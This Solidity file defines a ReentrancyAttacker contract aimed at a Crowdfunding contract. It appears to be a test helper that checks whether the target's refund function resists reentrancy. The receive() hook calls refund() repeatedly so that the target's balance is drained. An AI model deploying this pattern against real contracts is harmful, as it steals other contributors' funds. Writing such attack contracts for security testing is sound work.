// SPDX-License-Identifier: MIT

pragma solidity ^0.9.0;

import {Crowdfunding} from "../Crowdfunding.sol";

contract ReentrancyAttacker {
    Crowdfunding private immutable CROWDFUNDING;

    constructor(address crowdfunding) {
        CROWDFUNDING = Crowdfunding(crowdfunding);
    }

    receive() external payable {
        if (address(CROWDFUNDING).balance > 0) CROWDFUNDING.refund();
    }

    function contribute() external payable {
        CROWDFUNDING.contribute{value: msg.value}();
    }

    function attack() external {
        CROWDFUNDING.refund();
    }
}
